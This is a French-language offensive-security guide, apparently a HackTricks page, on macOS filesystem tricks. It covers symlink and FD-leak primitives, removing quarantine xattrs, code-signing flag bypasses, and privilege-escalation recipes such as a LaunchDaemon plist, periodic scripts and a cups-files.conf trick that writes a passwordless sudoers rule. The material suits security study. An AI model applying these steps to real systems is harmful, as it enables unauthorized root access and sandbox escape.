# <span class="translation-source-anchor" id="astuces-macos-fs"></span><span class="translation-source-anchor" id="macos-fs-tricks"></span>Astuces liées au système de fichiers de macOS

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="posix-permissions-combinations"></span>Combinaisons de permissions POSIX

Pour un **répertoire**, les trois bits de permission ont une signification différente de celle qu’ils ont pour un fichier ordinaire. `chmod(1)` appelle le bit d’exécution « **recherche** » lorsqu’il s’applique à un répertoire :<sup>[[2]](#references)</sup>

> `0100` Pour les fichiers, autoriser leur exécution par le propriétaire. Pour les répertoires, autoriser le propriétaire à y effectuer une **recherche**.

- **lecture** - vous pouvez **énumérer** les entrées du répertoire (lister leurs noms).
- **écriture** - vous pouvez **créer, renommer et supprimer des entrées** dans le répertoire. Notez qu’il s’agit d’une propriété du répertoire *contenant* le fichier, et non du fichier lui-même : vous pouvez supprimer un fichier que vous ne pouvez ni lire ni modifier, tant que vous pouvez écrire dans son répertoire parent.
  - Pour supprimer un **sous-répertoire**, celui-ci doit être vide, ce qui exige de disposer de droits suffisants pour supprimer tout ce qu’il contient.
  - Si le répertoire possède le **sticky bit** (`S_ISVTX`, comme `/tmp`), cette possibilité est restreinte : selon POSIX, un processus ne peut alors supprimer ou renommer les fichiers qu’il contient que s’il est propriétaire du fichier, propriétaire du répertoire ou dispose des privilèges appropriés.<sup>[[1]](#references)</sup>
- **exécution / recherche** - vous êtes **autorisé à traverser** le répertoire. La résolution d’un chemin localise chaque composant « dans le répertoire désigné par le composant précédent » ; ainsi, **perdre le droit de recherche sur un seul composant du préfixe du chemin rend tout ce qui se trouve en dessous inaccessible par ce chemin**, même si le fichier final est lisible par tous.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="dangerous-combinations"></span>Combinaisons dangereuses

**Comment écraser un fichier/dossier appartenant à root**, lorsque :

- Dans le chemin, un **répertoire parent appartient** à l’utilisateur
- Dans le chemin, un **répertoire parent appartient** à un **groupe d’utilisateurs** disposant d’un **accès en écriture**
- Un **groupe** d’utilisateurs dispose d’un accès en **écriture** au **fichier**

Avec n’importe laquelle de ces combinaisons, un attaquant pourrait **injecter** un **lien symbolique ou physique** au chemin attendu afin d’obtenir une capacité d’écriture arbitraire avec privilèges.

### <span class="translation-source-anchor" id="cas-particulier-dun-dossier-root-en-rx"></span><span class="translation-source-anchor" id="folder-root-rx-special-case"></span>Cas particulier d’un dossier réservé à root avec R+X

Ce cas découle directement de la règle de résolution des chemins décrite plus haut. Si un **répertoire n’accorde R+X qu’à root**, les fichiers qu’il contient sont inaccessibles *par leur chemin* à tous les autres utilisateurs — mais les **bits de permission des fichiers eux-mêmes peuvent rester permissifs**. Le répertoire est le seul obstacle.

Ainsi, toute primitive qui vous permet de faire sortir le fichier **de ce répertoire** — un processus privilégié qui **déplace/renomme/copie** un chemin choisi par l’attaquant vers un emplacement que vous *pouvez* traverser — permet une lecture arbitraire, sans qu’il soit nécessaire de contourner le mode de permission du fichier lui-même :

```bash
# Reproduce the primitive locally
sudo mkdir -p /tmp/locked && sudo chmod 700 /tmp/locked
sudo sh -c 'echo secret > /tmp/locked/data.txt; chmod 644 /tmp/locked/data.txt'

ls -l /tmp/locked/data.txt   # Permission denied: cannot even stat through the directory
cat /tmp/locked/data.txt     # Permission denied

# The file itself is mode 644 - only the parent directory's search bit blocks you.
sudo ls -l /tmp/locked/
```

Recherchez les programmes qui déplacent des fichiers avec des privilèges élevés (programmes d’installation, outils de rotation des journaux, collecteurs de rapports de plantage ou de diagnostic, fonctions de sauvegarde et d’« exportation ») et qui acceptent un chemin source fourni par un utilisateur disposant de privilèges moindres.

## <span class="translation-source-anchor" id="symbolic-link--hard-link"></span>Lien symbolique / lien physique

### <span class="translation-source-anchor" id="fichierdossier-aux-permissions-permissives"></span><span class="translation-source-anchor" id="permissive-filefolder"></span>Fichier/dossier aux permissions trop permissives

Si un processus privilégié écrit des données dans un **fichier** qui peut être **contrôlé** par un **utilisateur disposant de privilèges moindres**, ou qui peut avoir été **créé au préalable** par un tel utilisateur, celui-ci peut simplement **le faire pointer vers un autre fichier** au moyen d’un lien symbolique ou physique. Le processus privilégié écrira alors dans cet autre fichier.

Consultez les autres sections pour voir comment un attaquant pourrait **exploiter une écriture arbitraire pour élever ses privilèges**.

### <span class="translation-source-anchor" id="ouverture-avec-o_nofollow"></span><span class="translation-source-anchor" id="open-o_nofollow"></span>Ouverture de `O_NOFOLLOW`

D’après [`open(2)`](https://keith.github.io/xcode-man-pages/open.2.html) : *« Si `O_NOFOLLOW` est utilisé dans le masque et que le fichier cible transmis à `open()` est un lien symbolique, alors `open()` échouera. »* Seul le composant **final** est vérifié : tous les composants **intermédiaires** sont encore résolus et suivis. Un développeur qui a « protégé » une écriture avec `O_NOFOLLOW` reste donc vulnérable si un attaquant place un lien symbolique sur n’importe quel **répertoire parent** du chemin cible.<sup>[[3]](#references)</sup>

La même page de manuel décrit les options qui comblent effectivement cette lacune :<sup>[[3]](#references)</sup>

- **`O_NOFOLLOW_ANY`** — *« si ... un composant quelconque du chemin transmis à `open()` est un lien symbolique, alors `open()` échouera. »*
- **`O_RESOLVE_BENEATH`** — *« si ... la résolution du chemin indiqué sort du répertoire associé au fd, alors `openat()` échouera. »*

Sinon, les autres moyens d’empêcher la substitution d’un lien symbolique au milieu du chemin sont `openat()` avec un chemin relatif à un descripteur de répertoire déjà validé, ou `realpath()` suivi d’une nouvelle validation.

## .fileloc

Les fichiers portant l’extension **`.fileloc`** peuvent pointer vers d’autres applications ou binaires. Lorsqu’ils sont ouverts, c’est l’application ou le binaire vers lequel ils pointent qui est exécuté.\
Exemple :

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>URL</key>
    <string>file:///System/Applications/Calculator.app</string>
    <key>URLPrefix</key>
    <integer>0</integer>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="descripteurs-de-fichier"></span><span class="translation-source-anchor" id="file-descriptors"></span>Descripteurs de fichiers

### <span class="translation-source-anchor" id="leak-fd-no-o_cloexec"></span>Fuite de FD (sans `O_CLOEXEC`)

Si un appel à `open` ne comporte pas le flag `O_CLOEXEC`, le descripteur de fichier sera hérité par le processus enfant. Ainsi, si un processus privilégié ouvre un fichier privilégié et exécute un processus contrôlé par l’attaquant, celui-ci **héritera du FD associé au fichier privilégié**.

L’exemple canonique est l’**élévation locale de privilèges via `DYLD_PRINT_TO_FILE` dans OS X 10.10** ([SektionEins](https://www.sektioneins.de/en/blog/15-07-07-dyld_print_to_file_lpe.html)) :<sup>[[4]](#references)</sup>

- `dyld` prenait en compte `DYLD_PRINT_TO_FILE=/path` même dans les **binaires soumis à des restrictions (suid root)**, car cette variable était analysée en dehors de `processDyldEnvironmentVariable()`.
- Il exécutait `open(loggingPath, O_WRONLY | O_CREAT | O_APPEND, 0644)`, ce qui **créait un fichier appartenant à root à un chemin arbitraire**.
- Le FD n’était **jamais fermé et ne portait pas le flag close-on-exec** ; chaque processus enfant du binaire suid héritait donc d’un **FD permettant d’écrire dans un fichier appartenant à root**.
- L’exécution, par exemple, de `DYLD_PRINT_TO_FILE=/etc/target suid_binary` suivie de la récupération du numéro du FD hérité dans le processus enfant permettait d’écrire librement dans un fichier appartenant à root ; `fcntl(fd, F_SETFL, 0)` désactivait même `O_APPEND` pour permettre d’écraser le contenu au lieu d’y ajouter des données.

Le même schéma se retrouve chaque fois qu’un processus privilégié ouvre un fichier **avant** d’exécuter via `exec` un programme que vous contrôlez (outils auxiliaires, éditeurs de type `crontab` invoqués via `$EDITOR`, fichiers de journalisation ou de débogage ouverts à partir d’un chemin fourni par une variable d’environnement…). Énumérez les FD dont vous avez hérité avec :

```bash
# From inside the child process
ls -l /dev/fd/
# or
lsof -p $$
```

Tout ce qui précède `2` et pointe vers un fichier que vous ne pouvez pas ouvrir vous-même constitue une primitive d’écriture arbitraire (ou de lecture arbitraire).

## <span class="translation-source-anchor" id="avoid-quarantine-xattrs-tricks"></span>Éviter les astuces liées aux xattrs de quarantaine

### <span class="translation-source-anchor" id="remove-it"></span>Le supprimer

```bash
xattr -d com.apple.quarantine /path/to/file_or_app
```

### <span class="translation-source-anchor" id="uchg--uchange--uimmutable-flag"></span>Indicateur uchg / uchange / uimmutable

Si un fichier ou un dossier possède cet attribut d’immutabilité, il ne sera pas possible de lui ajouter un xattr.

```bash
echo asd > /tmp/asd
chflags uchg /tmp/asd # "chflags uchange /tmp/asd" or "chflags uimmutable /tmp/asd"
xattr -w com.apple.quarantine "" /tmp/asd
xattr: [Errno 1] Operation not permitted: '/tmp/asd'

ls -lO /tmp/asd
# check the "uchg" in the output
```

### <span class="translation-source-anchor" id="file-systems-without-xattr-support"></span>Systèmes de fichiers sans prise en charge des xattr

Tous les systèmes de fichiers que macOS peut monter ne stockent pas nativement les **attributs étendus**. HFS+ et APFS le font ; **FAT32, exFAT et (la plupart des) montages NFS ne le font pas** — macOS les émule en écrivant un fichier annexe **AppleDouble** nommé `._<filename>` ([The Eclectic Light Company](https://eclecticlight.co/2018/01/12/which-file-systems-and-cloud-services-preserve-extended-attributes/)).<sup>[[5]](#references)</sup>

C’est important pour la quarantaine, car la xattr ne persiste que si elle peut effectivement être écrite **puis relue** sur le même volume :

```bash
# Check whether a mount point round-trips xattrs at all
xattr -w com.apple.quarantine "0081;00000000;test;" /Volumes/SOMEUSB/file
xattr -p com.apple.quarantine /Volumes/SOMEUSB/file
ls -a /Volumes/SOMEUSB/          # look for the ._file AppleDouble companion
```

Si le volume est ensuite lu via un chemin qui ignore le fichier compagnon `._` (ou si ce fichier compagnon est retiré ou supprimé), le fichier arrive **sans indicateur de quarantaine** — et un `.app` non soumis à la quarantaine suffit pour s’échapper de l’App Sandbox, comme expliqué dans [macOS Sandbox Debug & Bypass](../macos-sandbox/macos-sandbox-debug-and-bypass/README.md#bypassing-quarantine-attribute).

### <span class="translation-source-anchor" id="comportement-de-writeextattr-acl-et-de-la-quarantaine-appledouble"></span><span class="translation-source-anchor" id="writeextattr-acl-and-appledouble-quarantine-behavior"></span>ACL writeextattr et comportement de quarantaine AppleDouble

Pour l’exemple d’ACL `writeextattr`, le mécanisme AppleDouble `com.apple.acl.text`, ainsi que les étapes de création et de validation du fichier annexe, voir [Reproduction du contournement de la quarantaine par AppleDouble/ACL](macos-appledouble-acl-quarantine-bypass.md).

## <span class="translation-source-anchor" id="bypass-signature-checks"></span>Contourner les vérifications de signature

### <span class="translation-source-anchor" id="contourner-les-vérifications-des-binaires-de-la-plateforme"></span><span class="translation-source-anchor" id="bypass-platform-binaries-checks"></span>Contourner les vérifications des binaires de plateforme

Certaines vérifications de sécurité déterminent si un binaire est un **binaire de plateforme**, par exemple pour autoriser la connexion à un service XPC. Cependant, comme le montre le contournement décrit sur https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/, il est possible de contourner cette vérification en utilisant un binaire de plateforme (comme /bin/ls) et en injectant l’exploit via dyld au moyen de la variable d’environnement `DYLD_INSERT_LIBRARIES`.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="contourner-les-indicateurs-cs_require_lv-et-cs_forced_lv"></span><span class="translation-source-anchor" id="bypass-flags-cs_require_lv-and-cs_forced_lv"></span>Contourner les flags `CS_REQUIRE_LV` et `CS_FORCED_LV`

Un binaire en cours d’exécution peut modifier ses propres flags pour contourner les vérifications à l’aide d’un code tel que :<sup>[[7]](#references)</sup>

```c
// Code from https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/
int pid = getpid();
NSString *exePath = NSProcessInfo.processInfo.arguments[0];

uint32_t status = SecTaskGetCodeSignStatus(SecTaskCreateFromSelf(0));
status |= 0x2000; // CS_REQUIRE_LV
csops(pid, 9, &status, 4); // CS_OPS_SET_STATUS

status = SecTaskGetCodeSignStatus(SecTaskCreateFromSelf(0));
NSLog(@"=====Inject successfully into %d(%@), csflags=0x%x", pid, exePath, status);
```



## <span class="translation-source-anchor" id="bypass-code-signatures"></span>Contourner les signatures de code

Les bundles contiennent le fichier **`_CodeSignature/CodeResources`**, qui contient le **hachage** de chaque **fichier** du **bundle**. Notez que le hachage de CodeResources est également **intégré à l’exécutable** ; nous ne pouvons donc pas non plus le modifier.

Cependant, la signature de certains fichiers n’est pas vérifiée : leur entrée dans la plist comporte la clé omit, comme ici :

```xml
<dict>
...
	<key>rules</key>
	<dict>
...
		<key>^Resources/.*\.lproj/locversion.plist$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>1100</real>
		</dict>
...
	</dict>
	<key>rules2</key>
...
		<key>^(.*/index.html)?\.DS_Store$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>2000</real>
		</dict>
...
		<key>^PkgInfo$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>20</real>
		</dict>
...
		<key>^Resources/.*\.lproj/locversion.plist$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>1100</real>
		</dict>
...
</dict>
```

Il est possible de calculer la signature d’une ressource depuis la ligne de commande avec :

```bash
openssl dgst -binary -sha1 /System/Cryptexes/App/System/Applications/Safari.app/Contents/Resources/AppIcon.icns | openssl base64
```

## <span class="translation-source-anchor" id="mount-dmgs"></span>Monter des dmg

Un utilisateur peut monter un dmg personnalisé, y compris par-dessus certains dossiers existants. Voici comment créer un paquet dmg avec un contenu personnalisé :

```bash
# Create the volume
hdiutil create /private/tmp/tmp.dmg -size 2m -ov -volname CustomVolName -fs APFS 1>/dev/null
mkdir /private/tmp/mnt

# Mount it
hdiutil attach -mountpoint /private/tmp/mnt /private/tmp/tmp.dmg 1>/dev/null

# Add custom content to the volume
mkdir /private/tmp/mnt/custom_folder
echo "hello" > /private/tmp/mnt/custom_folder/custom_file

# Detach it
hdiutil detach /private/tmp/mnt 1>/dev/null

# Next time you mount it, it will have the custom content you wrote

# You can also create a dmg from an app using:
hdiutil create -srcfolder justsome.app justsome.dmg
```

Habituellement, macOS monte les disques en communiquant avec le service Mach `com.apple.DiskArbitrarion.diskarbitrariond` (fourni par `/usr/libexec/diskarbitrationd`). Si le paramètre `-d` est ajouté au fichier plist de LaunchDaemons et que celui-ci est redémarré, il enregistrera les journaux, il enregistrera les journaux dans `/var/log/diskarbitrationd.log`.\
Cependant, il est possible d'utiliser des outils comme `hdik` et `hdiutil` pour communiquer directement avec le kext `com.apple.driver.DiskImages`.

## <span class="translation-source-anchor" id="arbitrary-writes"></span>Écritures arbitraires

### <span class="translation-source-anchor" id="scripts-shell-périodiques"></span><span class="translation-source-anchor" id="periodic-sh-scripts"></span>Scripts sh périodiques

Si votre script peut être interprété comme un **script shell**, vous pouvez écraser le script shell **`/etc/periodic/daily/999.local`** qui sera exécuté chaque jour.

Vous pouvez **simuler** une exécution de ce script avec : **`sudo periodic daily`**

### <span class="translation-source-anchor" id="démons"></span>Daemons

Écrivez un **LaunchDaemon** arbitraire comme **`/Library/LaunchDaemons/xyz.hacktricks.privesc.plist`** avec un fichier plist exécutant un script arbitraire tel que :

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple Computer//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
    <dict>
        <key>Label</key>
        <string>com.sample.Load</string>
        <key>ProgramArguments</key>
        <array>
            <string>/Applications/Scripts/privesc.sh</string>
        </array>
        <key>RunAtLoad</key>
        <true/>
    </dict>
</plist>
```

Générez simplement le script `/Applications/Scripts/privesc.sh` avec les **commandes** que vous souhaitez exécuter en tant que root.

### <span class="translation-source-anchor" id="sudoers-file"></span>Fichier sudoers

Si vous disposez d’un **accès en écriture arbitraire**, vous pourriez créer un fichier dans le dossier **`/etc/sudoers.d/`** pour vous accorder des privilèges **sudo**.

### <span class="translation-source-anchor" id="path-files"></span>Fichiers PATH

Le fichier **`/etc/paths`** est l’un des principaux endroits où la variable d’environnement PATH est définie. Vous devez être root pour l’écraser, mais si un script d’un **processus privilégié** exécute une **commande sans son chemin complet**, vous pourriez parvenir à **détourner** son exécution en modifiant ce fichier.

Vous pouvez également écrire des fichiers dans **`/etc/paths.d`** pour ajouter de nouveaux dossiers à la variable d’environnement `PATH`.

### cups-files.conf

Cette technique a été utilisée dans [cet article](https://www.kandji.io/blog/macos-audit-story-part1).<sup>[[8]](#references)</sup>

Créez le fichier `/etc/cups/cups-files.conf` avec le contenu suivant :

```
ErrorLog /etc/sudoers.d/lpe
LogFilePerm 777
<some junk>
```

Cela créera le fichier `/etc/sudoers.d/lpe` avec les permissions 777. Les données superflues à la fin servent à déclencher la création du journal d’erreurs.

Ensuite, écrivez dans `/etc/sudoers.d/lpe` la configuration nécessaire pour élever les privilèges, comme `%staff ALL=(ALL) NOPASSWD:ALL`.

Puis, modifiez à nouveau le fichier `/etc/cups/cups-files.conf` en indiquant `LogFilePerm 700` afin que le nouveau fichier sudoers devienne valide lors de l’invocation de `cupsctl`.

### <span class="translation-source-anchor" id="sandbox-escape"></span>Évasion de la sandbox

Il est possible de s’échapper de la sandbox macOS grâce à une écriture arbitraire dans le système de fichiers. Pour des exemples, consultez la page [Démarrage automatique de macOS](../../../../macos-auto-start-locations.md) ; une méthode courante consiste à écrire dans `~/Library/Preferences/com.apple.Terminal.plist` un fichier de préférences de Terminal qui exécute une commande au démarrage, puis à le lancer avec `open`.

## <span class="translation-source-anchor" id="générer-des-fichiers-modifiables-en-tant-quautres-utilisateurs"></span><span class="translation-source-anchor" id="generate-writable-files-as-other-users"></span>Créer des fichiers modifiables en tant qu’autres utilisateurs

Une technique très courante d’élévation de privilèges consiste à amener un **processus privilégié à créer un fichier pour vous** dans un répertoire que vous contrôlez, tout en conservant un **accès en écriture** à ce fichier. Deux éléments sont nécessaires :

1. Un répertoire qui vous appartient (ou dans lequel vous pouvez définir une **ACL héritable**), afin que tout ce qui y est créé hérite de vos permissions.
2. Un processus privilégié/`suid` auquel vous pouvez indiquer **où** créer un fichier — généralement au moyen d’une variable d’environnement de débogage ou de journalisation, d’un fichier de configuration ou de l’API XPC d’un processus auxiliaire.

C’est l’**ACL héritable** qui vous permet de modifier le fichier créé, même s’il appartient à un autre utilisateur. Les indicateurs d’héritage `file_inherit` / `directory_inherit` sont documentés dans [`chmod(1)`](https://keith.github.io/xcode-man-pages/chmod.1.html):<sup>[[2]](#references)</sup>

```bash
DIRNAME=/tmp/inherit_test
mkdir -p "$DIRNAME"

# file_inherit + directory_inherit => everything created inside is writable by me
chmod +a "$(whoami) allow read,write,append,execute,readattr,writeattr,readextattr,writeextattr,chown,delete,writesecurity,readsecurity,list,search,add_file,add_subdirectory,delete_child,file_inherit,directory_inherit" "$DIRNAME"

ls -lde "$DIRNAME"   # confirm the ACE is present
```

Désormais, tout fichier qu’un processus privilégié crée dans `$DIRNAME` est **modifiable par vous**. Si ce répertoire est également un emplacement dont le contenu est ensuite **exécuté en tant que root** (`/etc/periodic/*`, `/etc/cron.d`, `/etc/sudoers.d`, un répertoire LaunchDaemon...), cela permet une élévation directe des privilèges vers root. Consultez les sections [Fichier Sudoers](#sudoers-file) et [cups-files.conf](#cups-filesconf) ci-dessus pour savoir quoi écrire une fois que vous disposez du fichier.

Pour un exemple complet de la chaîne dans laquelle « une variable d’environnement amène un processus root à créer un fichier, et le FD vous est transmis », consultez la section [Fuite de FD (sans `O_CLOEXEC`)](#leak-fd-no-o_cloexec) ci-dessus.

## <span class="translation-source-anchor" id="posix-shared-memory"></span>Mémoire partagée POSIX

La **mémoire partagée POSIX** permet aux processus des systèmes d’exploitation conformes à POSIX d’accéder à une zone de mémoire commune, ce qui facilite une communication plus rapide qu’avec d’autres méthodes de communication interprocessus. Elle consiste à créer ou à ouvrir un objet de mémoire partagée avec `shm_open()`, à définir sa taille avec `ftruncate()`, puis à le mapper dans l’espace d’adressage du processus à l’aide de `mmap()`. Les processus peuvent alors lire et écrire directement dans cette zone de mémoire. Pour gérer les accès concurrents et éviter la corruption des données, des mécanismes de synchronisation tels que les mutex ou les sémaphores sont souvent utilisés. Enfin, les processus suppriment le mapping de la mémoire partagée et la ferment avec `munmap()` et `close()`, puis peuvent, facultativement, supprimer l’objet de mémoire avec `shm_unlink()`. Ce système est particulièrement efficace pour une communication interprocessus rapide dans les environnements où plusieurs processus doivent accéder rapidement à des données partagées.

<details>

<summary>Exemple de code du producteur</summary>

```c
// gcc producer.c -o producer -lrt
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>

int main() {
    const char *name = "/my_shared_memory";
    const int SIZE = 4096; // Size of the shared memory object

    // Create the shared memory object
    int shm_fd = shm_open(name, O_CREAT | O_RDWR, 0666);
    if (shm_fd == -1) {
        perror("shm_open");
        return EXIT_FAILURE;
    }

    // Configure the size of the shared memory object
    if (ftruncate(shm_fd, SIZE) == -1) {
        perror("ftruncate");
        return EXIT_FAILURE;
    }

    // Memory map the shared memory
    void *ptr = mmap(0, SIZE, PROT_READ | PROT_WRITE, MAP_SHARED, shm_fd, 0);
    if (ptr == MAP_FAILED) {
        perror("mmap");
        return EXIT_FAILURE;
    }

    // Write to the shared memory
    sprintf(ptr, "Hello from Producer!");

    // Unmap and close, but do not unlink
    munmap(ptr, SIZE);
    close(shm_fd);

    return 0;
}
```

</details>

<details>

<summary>Exemple de code consommateur</summary>

```c
// gcc consumer.c -o consumer -lrt
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>

int main() {
    const char *name = "/my_shared_memory";
    const int SIZE = 4096; // Size of the shared memory object

    // Open the shared memory object
    int shm_fd = shm_open(name, O_RDONLY, 0666);
    if (shm_fd == -1) {
        perror("shm_open");
        return EXIT_FAILURE;
    }

    // Memory map the shared memory
    void *ptr = mmap(0, SIZE, PROT_READ, MAP_SHARED, shm_fd, 0);
    if (ptr == MAP_FAILED) {
        perror("mmap");
        return EXIT_FAILURE;
    }

    // Read from the shared memory
    printf("Consumer received: %s\n", (char *)ptr);

    // Cleanup
    munmap(ptr, SIZE);
    close(shm_fd);
    shm_unlink(name); // Optionally unlink

    return 0;
}

```

</details>

## <span class="translation-source-anchor" id="macos-guarded-descriptors"></span>Descripteurs protégés de macOS

Les **descripteurs macOSCguarded** sont une fonctionnalité de sécurité introduite dans macOS pour renforcer la sûreté et la fiabilité des **opérations sur les descripteurs de fichiers** dans les applications utilisateur. Ces descripteurs protégés permettent d’associer des restrictions spécifiques, ou « gardes », aux descripteurs de fichiers ; le noyau fait respecter ces restrictions.

Cette fonctionnalité est particulièrement utile pour prévenir certaines catégories de vulnérabilités, comme **l’accès non autorisé aux fichiers** ou **les conditions de concurrence**. Ces vulnérabilités se produisent, par exemple, lorsqu’un thread accède à une description de fichier et **permet à un autre thread vulnérable d’y accéder**, ou lorsqu’un descripteur de fichier est **hérité** par un processus enfant vulnérable. Voici quelques fonctions liées à cette fonctionnalité :

- `guarded_open_np` : ouvre un descripteur de fichier avec une garde
- `guarded_close_np` : le ferme
- `change_fdguard_np` : modifie les indicateurs de garde d’un descripteur (y compris pour supprimer la protection de la garde)

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [POSIX.1-2024 — Définitions de base, chap. 4 (autorisations d’accès aux fichiers, protection des répertoires, résolution des chemins d’accès)](https://pubs.opengroup.org/onlinepubs/9799919799/basedefs/V1_chap04.html)
- [2] [`chmod(1)` page de manuel](https://keith.github.io/xcode-man-pages/chmod.1.html) (directory search/execute bit, ACL inheritance flags)
- [3] [`open(2)` page de manuel](https://keith.github.io/xcode-man-pages/open.2.html) (`O_NOFOLLOW`, `O_NOFOLLOW_ANY`, `O_RESOLVE_BENEATH`)
- [4] [SektionEins - Élévation locale de privilèges avec OS X 10.10 DYLD_PRINT_TO_FILE](https://www.sektioneins.de/en/blog/15-07-07-dyld_print_to_file_lpe.html) (leaked FD without close-on-exec)
- [5] [The Eclectic Light Company - Quels systèmes de fichiers et services cloud préservent les attributs étendus ?](https://eclecticlight.co/2018/01/12/which-file-systems-and-cloud-services-preserve-extended-attributes/)
- [7] [Mickey (Jhftss) - Une nouvelle ère d’évasions de la sandbox de macOS](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [8] [Kandji - Découverte de vulnérabilités Apple : l’histoire de l’audit de diskarbitrationd et storagekitd, partie 1](https://www.kandji.io/blog/macos-audit-story-part1)

{{#include ../../../../banners/hacktricks-training.md}}
